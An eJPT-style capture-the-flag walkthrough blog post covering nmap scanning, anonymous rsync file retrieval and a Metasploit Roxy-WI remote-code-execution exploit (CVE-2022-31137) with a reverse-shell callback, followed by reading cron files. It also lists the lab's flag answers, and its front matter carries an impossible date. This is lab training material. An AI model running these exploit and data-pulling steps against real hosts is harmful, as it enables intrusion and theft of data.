---
title: "Host & Network Penetration Testing: The Metasploit Framework CTF 2"
published: 2026-13-12
description: "Host & Network Penetration Testing: The Metasploit Framework CTF 2"
tags: [CTF, Pentest, Privilege Escalation]
category: CTF
---

Hey everyone! Welcome back to the eighth walkthrough in my eJPT series..

**Objective for Flag 1:**

> *"Enumerate the open port using Metasploit, and inspect the RSYNC banner closely; it might reveal something interesting."*

**Step 1: Scanning** `target1.ine.local` **with Nmap**

To see what services were running on `target1.ine.local` (`192.229.187.3`), I started with a service version scan.

nmap -sV target1.ine.local

**Flags Explained:**

- `-sV`: **Service Version Detection.** Probes open ports to identify the exact software and protocol version running on the host.

**Results:**

- **Port 873 (RSYNC):** Running `rsync (protocol version 31)` — the only open TCP port in the top 1,000 ports.

**What is RSYNC & Which Port Does It Use?**

**RSYNC (Remote Sync)** is a fast file synchronization and backup utility commonly used on Linux/Unix servers to copy and mirror directories over a network. By default, the RSYNC daemon listens on **TCP port 873**.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/8d696660-a7c1-46eb-9eab-672e6216e3be.png)

**Step 2: Listing RSYNC Modules & Inspecting the Banner**

To list all available RSYNC modules and their descriptions on `target1.ine.local`, I ran,

rsync rsync://target1.ine.local/

**Command Explained:**

- `rsync://target1.ine.local/`: Using the `rsync://` URI format without specifying a folder path queries the RSYNC daemon on port `873` for all public modules and prints each module's name alongside its description comment

**Results:**\
The server returned a single module named `backupwscohen`, and right inside its description banner was **Flag 1**

- **Module Discovered:** `backupwscohen`
- **Flag 1:** `FLAG1_c036c17688b24effa116d591958a40f0`

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/291f0069-1758-4114-aa9c-0073a139e14e.png)

**Flag 2: Syncing & Inspecting Files from the RSYNC Module**

**Objective for Flag 2:**

> *"The files on the RSYNC server hold valuable information. Explore the contents to find the flag."*

**Step 1: Listing Files Inside the** `backupwscohen` **Module**

Now that we knew the `backupwscohen` module existed on `target1.ine.local`, I queried its contents by appending the module name and a trailing slash (`/`) to the `rsync://` URI:

rsync rsync://target1.ine.local/backupwscohen/

**Command Explained:**

- `rsync://target1.ine.local/backupwscohen/`: Adding a trailing slash (`/`) tells `rsync` to list the files *inside* the `backupwscohen` module rather than just showing the module name.

**Results:**\
Three files appeared inside the module without asking for any password.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/138c2a1a-2494-419c-b96d-6735f4a8f05a.png)

**Step 2: Downloading All Files Locally with** `rsync -av`

To pull a local copy of everything inside `backupwscohen` onto my Kali machine, I created a folder (`rsync_files`) and synced the remote directory into it.

mkdir rsync_files

rsync -av rsync://target1.ine.local/backupwscohen/ ./rsync_files/

**Flags Explained:**

- `-a`: **Archive Mode.** Preserves file permissions, timestamps, and subdirectories recursively while syncing.
- `-v`: **Verbose Output.** Prints the name of every file being transferred in real time.
- `./rsync_files/`: **Local Destination.**

  Saves all downloaded files cleanly inside our newly created folder.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/32e30c29-15f5-4b31-80e6-cf12a00f9092.png)

**Step 3: Inspecting the Files & Capturing Flag 2**

Next, I moved into `rsync_files/`, listed the downloaded files, and checked `pii_data.xlsx`.

**What We Found:**

- **Flag 2:** `FLAG2_237b3467d9ac402f91c3c12176901c53`

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/203f226f-084f-442e-a684-1246465c7370.png)

**Flag 3: Exploiting Roxy-WI Web App on** `target2.ine.local`

**Objective for Flag 3:**

> *"Try exploiting the webapp to gain a shell using Metasploit on target2.ine.local."*

**Step 1: Scanning** `target2.ine.local` **& Fingerprinting Roxy-WI**

Pivoting to the second target host (`target2.ine.local` / `192.229.187.4`), I started with a service version scan using Nmap.

nmap -sV target2.ine.local

**Results:**

- **Port 80 (HTTP):**

  `Apache httpd 2.4.52 ((Ubuntu))`
- **Port 443 (HTTPS):** `Apache httpd 2.4.52`

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/909ec95f-a34f-4104-91a3-9fce85a63394.png)

Opening [`http://target2.ine.local`](http://ine.local) in the browser confirmed the exact web application running on the server: **Roxy-WI** (*"Welcome to Roxy-WI"*).

**What is Roxy-WI?**

**Roxy-WI** is a web-based management interface for HAProxy, Nginx, and Keepalived servers. Older versions (prior to `6.1.1.0`) contain a critical unauthenticated Remote Code Execution vulnerability (**CVE-2022-31137**) where unsanitized user input passed to system management endpoints lets an attacker execute arbitrary shell commands as `www-data`.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/735a7bed-9cdd-4a20-b5f3-427b057cc9f8.png)

**Step 2: Searching & Running the Roxy-WI Exploit in Metasploit**

Inside `msfconsole`, I searched for `Roxy-WI` modules.

search Roxy-WI

**Results:**\
Metasploit returned `exploit/linux/http/roxy_wi_exec`

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/f4edea29-2b70-4640-8155-00eca7bc6aaa.png)

Next, I loaded the module (`use 0`), configured the target host and my local Kali callback IP and launched the exploit.

set rhosts target2.ine.local

set lhost 192.229.187.2

run

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/48fa6e6f-a347-499d-b4f2-74a7f551d137.png)

**Step 3: Navigating to** `/` **& Capturing Flag 3**

Once inside the `www-data@target2` shell, I moved to the Linux root directory (`/`), listed its contents, and read `flag.txt`.

**What We Found:**

- **Flag 3:** `FLAG3_3b0332f61cf440f8acba9af8130db2e6`

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/d312bace-50d7-4e1b-a4f0-dbff53d934f6.png)

**Flag 4: Enumerating Scheduled Cron Jobs (**`/etc/cron.d/`**)**

**Objective for Flag 4:**

> *"Automated tasks can sometimes leave clues. Investigate scheduled jobs or running processes to uncover the hidden flag."*

**Connecting the Clue to Linux Cron Jobs**

When a prompt points you toward **"automated tasks"** or **"scheduled jobs"** on a Linux target, the first places to check are `/etc/crontab`, `/etc/cron.d/`, `/etc/cron.daily/` and `/etc/cron.hourly/`.

**What is** `cron`**?**

`cron` is Linux's built in job scheduler that runs commands or scripts automatically at set times or intervals (every minute, hour, day, etc.). Because cron job files in `/etc/cron.d/` are usually readable by any user on the system (`-rw-r--r--`), administrators or lab authors sometimes leave hardcoded secrets, scripts, or flags sitting right inside them.

**Step 1: Checking** `/etc/cron.d/` **for Custom Scheduled Tasks**

Still inside our `www-data@target2` shell on `target2.ine.local`, I listed all files inside `/etc/cron.d/`.

ls -la /etc/cron.d/

**Results:**\
Alongside the default system job, a custom file named `www-data-cron` immediately stood out!

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/aff11658-3d62-44ed-8817-223b7ba15833.png)

**Step 2: Reading** `www-data-cron` **to Capture Flag 4**

Next, I read the contents of `/etc/cron.d/www-data-cron` using `cat`.

cat /etc/cron.d/www-data-cron

Inside was a cron entry running every minute (`* * * * *`) as `www-data` that echoed **Flag 4** directly.

- www-data echo "FLAG4_8787ed85991c45d1a315862b8737eeb2"

**What We Found:**

- **Flag 4:** `FLAG4_8787ed85991c45d1a315862b8737eeb2`

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/c2166658-4874-408f-b17d-1029e7f7a986.png align="center")

Thanks for following along with this eighth eJPT walkthrough....
